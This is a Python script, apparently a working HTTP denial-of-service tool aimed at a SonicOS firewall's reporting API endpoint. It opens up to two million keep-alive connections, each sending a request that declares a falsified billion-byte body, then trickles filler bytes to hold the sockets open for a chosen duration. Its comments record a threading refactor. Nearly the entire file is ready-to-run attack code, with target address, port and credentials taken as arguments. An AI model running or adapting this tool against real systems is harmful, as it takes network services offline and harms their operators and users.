#coding:utf-8
"""
Author:Hou Yuling
Time:6/27/2022 4:24 PM
Updated: 2026-04-16 - Removed pthread_cancel dependency, using Event for graceful thread shutdown
"""

import socket
import time
import sys
import signal
import threading  # 改用 import threading 而不是 from threading import *
import requests
from requests.auth import HTTPDigestAuth
import json
import urllib3
import argparse
import logging
from datetime import datetime

urllib3.disable_warnings()

# Setup logging
log_file = "/tmp/ddos_http_{}.log".format(datetime.now().strftime('%Y%m%d_%H%M%S'))
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(message)s',
    handlers=[
        logging.FileHandler(log_file),
        logging.StreamHandler(sys.stdout)
    ]
)

parser = argparse.ArgumentParser(description="python DDOS.py --ip x.x.x.x --port xx --username xx --password xx --duration xx")
parser.add_argument('--ip', type=str, required=True, help='specify target ip')
parser.add_argument('--port', type=int, required=True, help='specify target port')
parser.add_argument('--username', type=str, required=True, help='specify username')
parser.add_argument('--password', type=str, required=True, help='specify password')
parser.add_argument('--duration', type=int, default=60, help='attack duration in seconds (default: 60)')
args = parser.parse_args()

MAX_CONN = 2000000
connection_lock = threading.BoundedSemaphore(value=MAX_CONN)  # 改用 threading.BoundedSemaphore
PORT = args.port
HOST = args.ip
DURATION = args.duration
PAGE = "/api/sonicos/reporting/status/system"

buf = ("GET %s HTTP/1.1\r\n"
       "Host: %s\r\n"
       "Referer: https://%s/\r\n"
       "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/101.0.4951.67 Safari/537.36\r\n"
       "Content-Length: 1000000000\r\n"
       "Connection:keep-alive"
       "\r\n" % (PAGE, HOST, HOST))

socks = []
# 使用 Event 代替全局布尔变量，这是关键改动
stop_event = threading.Event()  # 替代原来的 attack_running
socks_lock = threading.Lock()   # 添加锁保护共享的 socks 列表

def signal_handler(sig, frame):
    """Handle Ctrl+C and timeout signals"""
    logging.info("Received stop signal, shutting down...")
    stop_event.set()  # 使用 Event 的 set 方法

def conn_thread():
    """Create connections and send initial HTTP requests"""
    conn_count = 0
    logging.info("[*] Connection thread started")
    
    # 检查 stop_event 而不是 attack_running
    while not stop_event.is_set() and conn_count < MAX_CONN:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((HOST, PORT))
            s.send(bytes(buf, encoding='utf-8'))
            
            # 使用锁保护 socks 列表
            with socks_lock:
                socks.append(s)
            
            conn_count += 1
            
            if conn_count % 100 == 0:
                logging.info("[+] Connections established: %d" % conn_count)
                
        except Exception as ex:
            logging.debug("[-] Connection error: %s" % ex)
            time.sleep(0.5)
    
    logging.info("[*] Connection thread finished. Total connections: %d" % conn_count)

def send_thread():
    """Keep sending data through established connections"""
    loop_count = 0
    logging.info("[*] Send thread started")
    
    # 检查 stop_event 而不是 attack_running
    while not stop_event.is_set() and loop_count < 100:
        # 使用锁保护遍历时的 socks 列表
        with socks_lock:
            current_socks = socks[:]  # 复制一份，避免遍历时修改
        
        for s in current_socks:
            if stop_event.is_set():
                break
            try:
                s.send(bytes("ddos", encoding='utf-8'))
            except Exception as ex:
                logging.debug("[-] Send error: %s" % ex)
                # 使用锁保护删除操作
                with socks_lock:
                    if s in socks:
                        socks.remove(s)
                try:
                    s.close()
                except:
                    pass
        
        loop_count += 1
        if loop_count % 10 == 0:
            with socks_lock:
                active_count = len(socks)
            logging.info("[*] Send loop %d completed, active connections: %d" % (loop_count, active_count))
        
        time.sleep(1)
    
    logging.info("[*] Send thread finished")

def cleanup():
    """Close all sockets"""
    with socks_lock:
        count = len(socks)
        logging.info("[*] Cleaning up %d connections..." % count)
        for s in socks:
            try:
                s.close()
            except:
                pass
        socks.clear()  # 清空列表

if __name__ == "__main__":
    # Register signal handler
    signal.signal(signal.SIGINT, signal_handler)
    signal.signal(signal.SIGTERM, signal_handler)
    
    logging.info("=" * 50)
    logging.info("🔥 HTTP DDoS Attack Started")
    logging.info("Target: %s:%d" % (HOST, PORT))
    logging.info("Duration: %d seconds" % DURATION)
    logging.info("=" * 50)
    
    # Skip login due to Python 3.5 compatibility issue
    logging.info("[*] Skipping firewall login (Python 3.5 compatibility)")
    logging.info("[*] Starting attack directly...")
    
    # Start attack threads
    conn_th = threading.Thread(target=conn_thread, args=())
    send_th = threading.Thread(target=send_thread, args=())
    
    # 设置线程为守护线程，主线程退出时自动清理
    conn_th.daemon = True
    send_th.daemon = True
    
    conn_th.start()
    send_th.start()
    
    # Run for specified duration
    logging.info("[*] Attack running for %d seconds..." % DURATION)
    time.sleep(DURATION)
    
    # Stop attack - 使用 Event 优雅停止
    logging.info("[*] Stopping attack...")
    stop_event.set()  # 设置停止标志
    
    # 等待线程结束（最多10秒）
    conn_th.join(timeout=10)
    send_th.join(timeout=10)
    
    # Cleanup
    cleanup()
    
    logging.info("=" * 50)
    logging.info("✅ HTTP DDoS Attack Completed")
    logging.info("Log saved to: %s" % log_file)
    logging.info("=" * 50)
    
    sys.exit(0)